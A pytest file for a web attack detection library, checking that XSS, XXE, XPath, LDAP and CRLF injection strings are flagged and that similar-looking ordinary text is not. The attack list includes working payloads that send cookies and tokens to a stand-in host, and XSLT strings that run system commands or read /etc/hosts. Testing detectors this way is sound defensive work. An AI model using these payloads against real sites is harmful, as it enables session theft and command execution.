"""Script, markup, XML, XPath, LDAP and header forms added after 1.4.0, each next to ordinary text that resembles it."""
import time
from urllib.parse import quote, quote_plus

import pytest

from sentineld import Severity, scan_payload, scan_request


def found(value, minimum=Severity.MEDIUM):
    return {(f.category, f.technique) for f in scan_payload(value) if f.severity >= minimum}


ATTACKS = [
    # leaving an attribute, a string or a tag
    ('"><b>x', "xss", "markup_breakout"),
    ("'><svg>", "xss", "markup_breakout"),
    ("</title><h1>x", "xss", "markup_breakout"),
    ("'}confirm(4);{'", "xss", "js_breakout"),
    ("'+alert(1)+'", "xss", "js_breakout"),
    ("`-alert(1)-`", "xss", "js_breakout"),
    ("};alert(1);//", "xss", "js_breakout"),
    ("${confirm(4)}", "xss", "js_breakout"),
    # calls that avoid the name of the function
    ("a=eval;b=alert;a(b(1))", "xss", "indirect_call"),
    (r"self['c\157nfirm'](4)", "xss", "indirect_call"),
    ("self['ale'+'rt'](1)", "xss", "indirect_call"),
    ('[]["filter"]["constructor"]("x")()', "xss", "indirect_call"),
    ("[4].some(confirm)", "xss", "indirect_call"),
    ("Function`alert(1)```", "xss", "indirect_call"),
    ("Reflect.apply(alert,null,[1])", "xss", "indirect_call"),
    # what the script is for
    ("fetch('//a.example/?'+document.cookie)", "xss", "data_theft"),
    ("new Image().src='//a.example/?'+document.cookie", "xss", "data_theft"),
    ("navigator.sendBeacon('//a.example',localStorage.token)", "xss", "data_theft"),
    ("location=name", "xss", "data_theft"),
    ("x.innerHTML=location.hash.slice(1)", "xss", "data_theft"),
    # tags
    ("<script x> alert(1)", "xss", "script_tag"),
    ("<script>throw onerror=confirm,'pet'</script>", "xss", "script_tag"),
    ("<scr\u0131pt>alert(1)</scr\u0131pt>", "xss", "script_tag"),
    ("<x oncontentvisibilityautostatechange=alert(1)>", "xss", "event_handler"),
    ("<link rel=stylesheet href=//a.example/x.css>", "xss", "html_injection"),
    ("<button formaction=//a.example>", "xss", "html_injection"),
    ('<applet code="x.class">', "xss", "html_injection"),
    ("<span datasrc=#x datafld=y></span>", "xss", "html_injection"),
    ("import('//a.example/x.js')", "xss", "html_injection"),
    ("[size=4 style=expression(f(4))]b[/size]", "xss", "html_injection"),
    # XML
    ('<a xmlns:i="http://www.w3.org/2001/XInclude"><i:include href="x"/></a>', "xxe", "external_entity"),
    ("<xsl:value-of select=\"document('/etc/hosts')\"/>", "xxe", "stylesheet_injection"),
    ("<xsl:value-of select=\"php:function('system','ls')\"/>", "xxe", "stylesheet_injection"),
    ('<xsl:include href="http://a.example/x"/>', "xxe", "stylesheet_injection"),
    ('<msxsl:script language="C#">x</msxsl:script>', "xxe", "stylesheet_injection"),
    ('<?xml-stylesheet href="http://a.example/pets.xsl" type="text/xsl"?>', "xxe", "stylesheet_injection"),
    # XPath and LDAP
    ("' or count(/*)=1 or '1'='2", "xpath", "expression_injection"),
    ("x' or name()='user' or 'x'='y", "xpath", "expression_injection"),
    ("'] | //user/* | //x['", "xpath", "expression_injection"),
    ("' or doc('http://a.example/x') or '", "xpath", "expression_injection"),
    ("//user[position()=1]/child::node()", "xpath", "expression_injection"),
    ("x)!(mail=*", "ldap", "filter_injection"),
    # headers
    (r"x\r\nSet-Cookie:a=b", "crlf", "header_injection"),
    ("/pets%0dmy-header:1", "crlf", "header_injection"),
]


@pytest.mark.parametrize("value, category, technique", ATTACKS)
def test_attack(value, category, technique):
    assert (category, technique) in found(value)


@pytest.mark.parametrize("value", [v for v, *_ in ATTACKS if v[0] != "/"])
def test_attack_in_a_request(value):
    for encoded in (quote(value), quote_plus(value)):
        assert any(f.severity >= Severity.MEDIUM for f in scan_request("GET", "/a?b=c&q=" + encoded))


@pytest.mark.parametrize("value", [
    '"hi" > "there"', '"a">b', 'He said "yes" -> <b>ok</b>', "5\" > 4\" <approx", '<a href="https://example.com">site</a>',
    '<p class="x">Merhaba <b>dünya</b></p>', '<iframe src="https://www.youtube.com/embed/abc"></iframe>', "<html><body><h1>Hi</h1></body></html>",
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><path d="M0 0"/></svg>', '<xsl:value-of select="name"/>', '<?xml version="1.0"?><a/>',
    '<project xmlns="http://maven.apache.org/POM/4.0.0" xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 http://maven.apache.org/xsd/maven-4.0.0.xsd">',
    'alert("Merhaba")', '["a","b"].forEach(alert);', "[1, 2].map(String)", "the `alert(1)` call", "`alert` ve `function` farkı",
    "use `setTimeout` or `setInterval`", "let f = `a`; alert(f)", "let a = 'x'; alert(a);", 'a = prompt("x"); b = a', "}; alert(1);", "${name}", "${fetchData()}",
    'window["name"]', "obj['a']['b']", 'let x = []; x["a"]', "document.cookie nedir?", "fetch('/article/1')", "open localStorage in Chrome",
    "location=Istanbul", "location=name of city", 'location.href = "/home"', 'elem.innerHTML = "<b>x</b>"', 'import React from "react"', 'import "./style.css"',
    "[url=https://example.com]x[/url]", "[link](https://example.com)", "a[1] | /b", '"x" | /path', "self::method()", "parent::__construct()", "div::before",
    "O'Neil and count (3)", "the 'name' and count(*)", "(a) !(b=c)", "Merhaba\nNot: yarın gel", r"a\r\nb: c", "layer 2 switch", "I <3 you", '"><" emoji',
])
def test_ordinary_text(value):
    assert found(value) == set()
    assert not [f for f in scan_request("GET", "/s?page=1&q=" + quote_plus(value) + "&lang=tr") if f.severity >= Severity.MEDIUM]


@pytest.mark.parametrize("unit", [
    '"><', '">', "</title>", "<script a>", "<script>throw", "<script b ", "'}", "'} alert(", "` alert(a) ", ");alert(", "`", "a=alert;", "a=alert,a", "['\\145",
    "['a\\1", "self['a' ", "[]['a']", "[].", "function`a", "settimeout`a ", "fetch(", "fetch(a", ".src='", "location=", "<link b ", "<a ", "<a formaction",
    "import(", "[url ", "xmlns:a='", "<xsl:value-of ", "<xsl:include ", "<?xml-stylesheet ", "' or count(", "'] | /", "']|/a", "child::", "/*[1]", ")!(a",
    "\\r\\n", "/a\n", "/a\nb-", "innerhtml=",
])
def test_hostile_input_cannot_stall_the_new_signatures(unit):
    start = time.perf_counter()
    scan_payload(unit * (100_000 // len(unit)))
    assert time.perf_counter() - start < 2
